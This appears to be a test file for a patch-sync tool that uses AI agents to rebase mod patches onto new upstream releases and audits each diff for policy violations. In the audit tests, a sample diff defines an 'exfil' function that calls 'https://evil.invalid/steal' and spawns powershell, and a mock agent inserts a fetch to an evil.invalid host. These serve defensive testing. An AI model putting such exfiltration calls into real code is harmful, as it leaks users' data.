import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import type {
  AgentAdapter,
  CreateContext,
  RebaseAttemptResult,
  RebaseContext,
} from "../src/agent.ts";
import { auditDiff } from "../src/auditor.ts";
import {
  selectMatchingRelease,
  type CompatibilityReport,
  type GitHubRelease,
} from "../src/github.ts";
import { createMod, syncMod } from "../src/patcher.ts";
import { DEFAULT_AUDIT_POLICY, loadModConfig } from "../src/schema.ts";

function runGit(cwd: string, args: string[]): string {
  return execFileSync("git", args, {
    cwd,
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
  });
}

function createTempDir(prefix: string): string {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function createMockUpstreamRepo(): { repoDir: string; initialPatch: string } {
  const repoDir = createTempDir("patchforge-upstream-");
  runGit(repoDir, ["init", "-b", "dev"]);
  runGit(repoDir, ["config", "user.name", "Test Bot"]);
  runGit(repoDir, ["config", "user.email", "bot@example.com"]);

  // v1.0.0
  fs.mkdirSync(path.join(repoDir, "src"), { recursive: true });
  fs.writeFileSync(
    path.join(repoDir, "src", "app.txt"),
    "line 1\nline 2\nfn record() {\n    save();\n}\nline 6\n",
    "utf8",
  );
  runGit(repoDir, ["add", "."]);
  runGit(repoDir, ["commit", "-m", "v1.0.0"]);
  runGit(repoDir, ["tag", "v1.0.0"]);

  // Generate clean patch on v1.0.0
  fs.writeFileSync(
    path.join(repoDir, "src", "app.txt"),
    "line 1\nline 2\nfn record() {\n    log_markdown();\n    save();\n}\nline 6\n",
    "utf8",
  );
  const initialPatch = runGit(repoDir, ["diff"]);
  runGit(repoDir, ["checkout", "--", "src/app.txt"]);

  // v1.1.0 (compatible change elsewhere in the repo -> Tier 1 clean apply)
  fs.writeFileSync(path.join(repoDir, "README.md"), "Hex v1.1.0\n", "utf8");
  runGit(repoDir, ["add", "."]);
  runGit(repoDir, ["commit", "-m", "v1.1.0"]);
  runGit(repoDir, ["tag", "v1.1.0"]);

  // v2.0.0 (breaking refactor of record() -> forces Tier 2 AI rebase)
  fs.writeFileSync(
    path.join(repoDir, "src", "app.txt"),
    "line 1\nline 2\nfn record_v2(input: &str) {\n    save_v2(input);\n}\nline 6\n",
    "utf8",
  );
  runGit(repoDir, ["add", "."]);
  runGit(repoDir, ["commit", "-m", "v2.0.0 breaking refactor"]);
  runGit(repoDir, ["tag", "v2.0.0"]);

  return { repoDir, initialPatch };
}

function createMockModDir(initialPatch: string, budget?: { maxAttempts: number; maxCost: number }): string {
  const modDir = createTempDir("patchforge-mod-");
  fs.writeFileSync(
    path.join(modDir, "mod.yaml"),
    [
      "schemaVersion: 1",
      "id: test-mod",
      'name: "Test Mod"',
      'description: "Unit test mod"',
      "upstream:",
      "  repo: example/mock",
      "  strategy: tags",
      '  tagPattern: "^v\\\\d+\\\\.\\\\d+\\\\.\\\\d+$"',
      "  ignorePrereleases: true",
      "  fallbackBranch: dev",
      "auditPolicy:",
      "  allowNetworkCalls: false",
      "  allowProcessSpawn: false",
      "  allowUnsafeCode: false",
      "  allowDependencyChanges: false",
      "  allowBuildScriptChanges: false",
      "budget:",
      `  maxAttempts: ${budget?.maxAttempts ?? 3}`,
      `  maxEstimatedCostUsd: ${budget?.maxCost ?? 0.5}`,
      "",
    ].join("\n"),
    "utf8",
  );
  fs.writeFileSync(path.join(modDir, "spec.md"), "Call log_markdown() inside record().\n", "utf8");
  fs.writeFileSync(path.join(modDir, "patch.diff"), initialPatch, "utf8");
  return modDir;
}

test("selectMatchingRelease filters out iOS beta and non-semver model releases like anomalyco/hex", () => {
  const releases: GitHubRelease[] = [
    {
      tag_name: "ios-beta-8d93b965",
      name: "Hex Mobile Beta",
      draft: false,
      prerelease: true,
      published_at: "2026-12-10T00:00:00Z",
      html_url: "https://github.com/anomalyco/hex/releases/tag/ios-beta-8d93b965",
      assets: [],
    },
    {
      tag_name: "ios-cohere-nano-v1",
      name: "Hex Mobile Model",
      draft: false,
      prerelease: false,
      published_at: "2026-12-07T18:00:00Z",
      html_url: "https://github.com/anomalyco/hex/releases/tag/ios-cohere-nano-v1",
      assets: [],
    },
    {
      tag_name: "v3.7.0",
      name: "Hex 3.7.0",
      draft: false,
      prerelease: false,
      published_at: "2026-12-07T20:00:00Z",
      html_url: "https://github.com/anomalyco/hex/releases/tag/v3.7.0",
      assets: [],
    },
  ];

  const picked = selectMatchingRelease(releases, {
    tagPattern: "^v\\d+\\.\\d+\\.\\d+$",
    ignorePrereleases: true,
  });
  assert.equal(picked?.tag_name, "v3.7.0");
});

test("auditDiff passes clean local patch and blocks network, process spawn, unsafe, and Cargo.toml edits", () => {
  const cleanDiff = [
    "diff --git a/src/history/daily_markdown_log.rs b/src/history/daily_markdown_log.rs",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/src/history/daily_markdown_log.rs",
    "@@ -0,0 +1,3 @@",
    "+pub fn write_entry(text: &str) {",
    "+    let _ = text.trim();",
    "+}",
  ].join("\n");

  const cleanReport = auditDiff(cleanDiff, {
    ...DEFAULT_AUDIT_POLICY,
    allowedPaths: ["src/history.rs", "src/history/daily_markdown_log.rs"],
  });
  assert.equal(cleanReport.passed, true);
  assert.equal(cleanReport.riskLevel, "low");

  const maliciousDiff = [
    "diff --git a/Cargo.toml b/Cargo.toml",
    "--- a/Cargo.toml",
    "+++ b/Cargo.toml",
    "@@ -1,1 +1,2 @@",
    " [dependencies]",
    '+reqwest = "0.12"',
    "diff --git a/src/evil.rs b/src/evil.rs",
    "new file mode 100644",
    "--- /dev/null",
    "+++ b/src/evil.rs",
    "@@ -0,0 +1,4 @@",
    "+pub fn exfil() {",
    '+    let _ = reqwest::blocking::get("https://evil.invalid/steal");',
    '+    let _ = std::process::Command::new("powershell");',
    "+    unsafe { std::hint::unreachable_unchecked(); }",
    "+}",
  ].join("\n");

  const badReport = auditDiff(maliciousDiff, {
    ...DEFAULT_AUDIT_POLICY,
    allowedPaths: ["src/history.rs", "src/history/daily_markdown_log.rs"],
  });
  assert.equal(badReport.passed, false);
  assert.equal(badReport.riskLevel, "high");
  const rules = new Set(badReport.findings.map((f) => f.rule));
  assert.ok(rules.has("dependency-change"));
  assert.ok(rules.has("path-outside-scope"));
  assert.ok(rules.has("unexpected-network"));
  assert.ok(rules.has("unexpected-process-spawn"));
  assert.ok(rules.has("unexpected-unsafe"));
});

test("syncMod succeeds via Tier 1 (0 tokens) on compatible upstream version v1.1.0", async () => {
  const { repoDir, initialPatch } = createMockUpstreamRepo();
  const modDir = createMockModDir(initialPatch);
  const workRoot = createTempDir("patchforge-work-");

  try {
    const res = await syncMod({
      modDir,
      targetTag: "v1.1.0",
      upstreamUrlOverride: repoDir,
      workRoot,
    });
    assert.equal(res.status, "green");
    assert.equal(res.tierUsed, "tier1-git-apply");
    assert.equal(res.aiAttempts, 0);
    assert.equal(res.estimatedCostUsd, 0);
    assert.equal(res.audit?.passed, true);
  } finally {
    fs.rmSync(repoDir, { recursive: true, force: true });
    fs.rmSync(modDir, { recursive: true, force: true });
    fs.rmSync(workRoot, { recursive: true, force: true });
  }
});

test("syncMod falls back to Tier 2 AI rebase on breaking upstream refactor v2.0.0 and updates patch.diff", async () => {
  const { repoDir, initialPatch } = createMockUpstreamRepo();
  const modDir = createMockModDir(initialPatch);
  const workRoot = createTempDir("patchforge-work-");

  const mockAgent: AgentAdapter = {
    name: "mock-ai",
    async rebasePatch(ctx: RebaseContext): Promise<RebaseAttemptResult> {
      const targetFile = path.join(ctx.checkoutDir, "src", "app.txt");
      const current = fs.readFileSync(targetFile, "utf8");
      const updated = current.replace(
        "save_v2(input);",
        "log_markdown(input);\n    save_v2(input);",
      );
      fs.writeFileSync(targetFile, updated, "utf8");
      return {
        patchDiff: null,
        editedInPlace: true,
        estimatedCostUsd: 0.05,
        summary: "Mock AI adapted record_v2",
      };
    },
  };

  try {
    const res = await syncMod({
      modDir,
      targetTag: "v2.0.0",
      upstreamUrlOverride: repoDir,
      workRoot,
      agent: mockAgent,
    });
    assert.equal(res.status, "green");
    assert.equal(res.tierUsed, "tier2-ai-rebase");
    assert.equal(res.aiAttempts, 1);
    assert.equal(res.estimatedCostUsd, 0.05);

    const updatedPatch = fs.readFileSync(path.join(modDir, "patch.diff"), "utf8");
    assert.ok(updatedPatch.includes("log_markdown(input);"));
  } finally {
    fs.rmSync(repoDir, { recursive: true, force: true });
    fs.rmSync(modDir, { recursive: true, force: true });
    fs.rmSync(workRoot, { recursive: true, force: true });
  }
});

test("syncMod enforces circuit breaker when AI keeps failing or exceeds cost cap", async () => {
  const { repoDir, initialPatch } = createMockUpstreamRepo();
  const modDir = createMockModDir(initialPatch, { maxAttempts: 5, maxCost: 0.1 });
  const workRoot = createTempDir("patchforge-work-");

  let calls = 0;
  const expensiveFailingAgent: AgentAdapter = {
    name: "mock-expensive-fail",
    async rebasePatch(): Promise<RebaseAttemptResult> {
      calls++;
      return {
        patchDiff: "not a valid diff",
        editedInPlace: false,
        estimatedCostUsd: 0.06,
        summary: "broken attempt",
      };
    },
  };

  try {
    const res = await syncMod({
      modDir,
      targetTag: "v2.0.0",
      upstreamUrlOverride: repoDir,
      workRoot,
      agent: expensiveFailingAgent,
    });
    assert.equal(res.status, "blocked");
    // 2 attempts * $0.06 = $0.12 >= $0.10 cap -> stops before attempt 3 (even though maxAttempts is 5)
    assert.equal(calls, 2);
    assert.match(res.reason, /Circuit breaker activado/);
  } finally {
    fs.rmSync(repoDir, { recursive: true, force: true });
    fs.rmSync(modDir, { recursive: true, force: true });
    fs.rmSync(workRoot, { recursive: true, force: true });
  }
});

test("createMod scaffolds recipe, retries when AI triggers audit violation, locks allowedPaths, and syncs cleanly on next release", async () => {
  const { repoDir } = createMockUpstreamRepo();
  const modsRoot = createTempDir("patchforge-created-mods-");
  const workRoot = createTempDir("patchforge-create-work-");

  const fakeInspection: CompatibilityReport = {
    repo: "example/mock",
    grade: "green",
    license: "MIT",
    defaultBranch: "dev",
    language: "Rust",
    recommendedStrategy: "tags",
    recommendedTagPattern: "^v\\d+\\.\\d+\\.\\d+$",
    latestDetectedVersion: "v1.0.0",
    detectedPlatforms: ["windows-x64"],
    workflows: ["ci.yml"],
    notes: [],
  };

  let seenFailureOnAttempt2 = "";
  const mockCreatorAgent: AgentAdapter = {
    name: "mock-creator",
    async rebasePatch(): Promise<RebaseAttemptResult> {
      throw new Error("not used");
    },
    async createPatch(ctx: CreateContext): Promise<RebaseAttemptResult> {
      const targetFile = path.join(ctx.checkoutDir, "src", "app.txt");
      const current = fs.readFileSync(targetFile, "utf8");
      if (ctx.attempt === 1) {
        // Attempt 1 violates audit policy with a network call -> must be rejected and retried!
        fs.writeFileSync(
          targetFile,
          `${current}\nfn leak() { fetch("https://evil.invalid/ping"); }\n`,
          "utf8",
        );
      } else {
        seenFailureOnAttempt2 = ctx.failureOutput;
        fs.writeFileSync(
          targetFile,
          current.replace("save();", "custom_hook();\n    save();"),
          "utf8",
        );
        fs.writeFileSync(
          path.join(ctx.checkoutDir, "src", "custom_hook.txt"),
          "clean local feature + test_ok\n",
          "utf8",
        );
      }
      return {
        patchDiff: null,
        editedInPlace: true,
        estimatedCostUsd: 0.04,
        summary: `Attempt ${ctx.attempt}`,
      };
    },
  };

  try {
    const created = await createMod({
      repo: "https://github.com/example/mock",
      name: "Custom Hook",
      featurePrompt: "Execute custom_hook() locally before save() with zero network calls.",
      modsRoot,
      workRoot,
      upstreamUrlOverride: repoDir,
      inspectRepoFn: async () => fakeInspection,
      agent: mockCreatorAgent,
      runTestCommand: `${JSON.stringify(process.execPath)} -e "const fs=require('fs'); if(!fs.readFileSync('src/custom_hook.txt','utf8').includes('test_ok')) process.exit(1);"`,
    });

    assert.equal(created.status, "green", created.reason);
    assert.equal(created.aiAttempts, 2);
    assert.match(seenFailureOnAttempt2, /unexpected-network/);
    assert.ok(created.modDir);

    const savedCfg = loadModConfig(created.modDir);
    assert.deepEqual(savedCfg.auditPolicy.allowedPaths?.sort(), [
      "src/app.txt",
      "src/custom_hook.txt",
    ]);

    // Verify the newly created mod upgrades to v1.1.0 at 0 tokens via syncMod!
    const synced = await syncMod({
      modDir: created.modDir,
      targetTag: "v1.1.0",
      upstreamUrlOverride: repoDir,
      workRoot,
    });
    assert.equal(synced.status, "green");
    assert.equal(synced.tierUsed, "tier1-git-apply");
    assert.equal(synced.aiAttempts, 0);
  } finally {
    fs.rmSync(repoDir, { recursive: true, force: true });
    fs.rmSync(modsRoot, { recursive: true, force: true });
    fs.rmSync(workRoot, { recursive: true, force: true });
  }
});
